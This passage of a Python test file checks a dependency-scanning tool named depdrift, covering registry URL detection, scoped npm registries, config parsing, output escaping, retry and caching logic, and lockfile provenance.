    assert _is_public_npm_registry("https://registry.npmjs.org/")
    assert _is_public_npm_registry("https://registry.yarnpkg.com/")
    assert not _is_public_npm_registry("http://registry.npmjs.org/")
    assert not _is_public_npm_registry("https://registry.npmjs.org:8443/")
    assert not _is_public_npm_registry("https://registry.npmjs.org/proxy/")


def test_npmrc_scoped_registry_only_marks_matching_scope(monkeypatch, tmp_path):
    from depdrift.cli import _scan

    (tmp_path / "package.json").write_text(
        json.dumps(
            {
                "dependencies": {
                    "@private/pkg": "1.0.0",
                    "public-pkg": "1.0.0",
                }
            }
        ),
        encoding="utf-8",
    )
    (tmp_path / ".npmrc").write_text(
        "@private:registry=https://packages.example.test/npm/\n",
        encoding="utf-8",
    )

    class FakeRegistry:
        def fetch_cached(self, name, **kwargs):
            return RegistryInfo(name, "npm", found=True)

    monkeypatch.setattr("depdrift.cli.make_registry", lambda _: FakeRegistry())
    monkeypatch.setattr("depdrift.cli.fetch_cves", lambda *args, **kwargs: [])
    reports = _scan(tmp_path, False, False, None, {})
    by_name = {report.dependency.name: report for report in reports}
    assert by_name["@private/pkg"].dependency.source == "custom-registry"
    assert by_name["@private/pkg"].registry.error == "non-registry dependency source"
    assert by_name["public-pkg"].dependency.source is None
    assert by_name["public-pkg"].registry.found is True


def test_config_invalid_utf8_is_reported(tmp_path):
    import pytest

    from depdrift.config import load_config

    (tmp_path / ".depdriftrc").write_bytes(b"\xff")
    with pytest.raises(ValueError, match="Cannot read configuration"):
        load_config(tmp_path)


def test_console_explanation_escapes_rich_markup():
    import io

    from rich.console import Console

    from depdrift.output import console_report

    report = HealthReport(
        dependency=Dependency("pkg", "1.0.0", "npm", "package.json"),
        score=50,
        explain=["license: [bold]spoofed[/bold]"],
    )
    output = io.StringIO()
    console_report([report], Console(file=output, force_terminal=False), explain=True)
    assert "[bold]spoofed[/bold]" in output.getvalue()


def test_registry_retries_unknown_responses(monkeypatch):
    from depdrift.models import RegistryInfo
    from depdrift.registries.base import BaseRegistry

    class FlakyRegistry(BaseRegistry):
        ecosystem = "test"

        def __init__(self):
            self.calls = 0

        def fetch(self, name):
            self.calls += 1
            if self.calls < 3:
                return RegistryInfo(name, self.ecosystem, found=None, error="timeout")
            return RegistryInfo(name, self.ecosystem, found=True)

    monkeypatch.setattr("depdrift.registries.base.time.sleep", lambda _: None)
    registry = FlakyRegistry()
    assert registry.fetch_cached("pkg", use_cache=False).found is True
    assert registry.calls == 3


def test_registry_discards_cache_entries_with_invalid_score_data(monkeypatch):
    from depdrift.models import RegistryInfo
    from depdrift.registries.base import BaseRegistry

    class FakeRegistry(BaseRegistry):
        ecosystem = "pypi"

        def fetch(self, name):
            return RegistryInfo(
                name=name,
                ecosystem=self.ecosystem,
                found=True,
                weekly_downloads=120,
                downloads_known=True,
            )

    monkeypatch.setattr(
        "depdrift.registries.base._cache.get",
        lambda *args, **kwargs: {
            "name": "pkg",
            "ecosystem": "pypi",
            "weekly_downloads": "not-a-number",
        },
    )
    monkeypatch.setattr("depdrift.registries.base._cache.set", lambda *args, **kwargs: None)
    registry = FakeRegistry()
    result = registry.fetch_cached("pkg")
    assert result.found is True
    assert result.weekly_downloads == 120


def test_cache_keys_do_not_collide_for_module_paths():
    from depdrift.cache import _key

    assert _key("go", "example.com/a__b") != _key("go", "example.com/a/b")


def test_package_lock_keeps_same_version_from_different_origins(tmp_path):
    path = _write(
        str(tmp_path),
        "package-lock.json",
        json.dumps(
            {
                "packages": {
                    "": {},
                    "node_modules/shared": {
                        "version": "1.0.0",
                        "resolved": "https://registry.npmjs.org/shared/-/shared-1.0.0.tgz",
                    },
                    "node_modules/a/node_modules/shared": {
                        "version": "1.0.0",
                        "resolved": "https://packages.example.test/npm/shared/-/shared-1.0.0.tgz",
                    },
                }
            }
        ),
    )
    deps = [d for d in PackageLockParser().parse(path) if d.name == "shared"]
    # Same name and version, different provenance: both must be preserved.
    assert len(deps) == 2
    assert {d.source for d in deps} == {None, "custom-registry"}
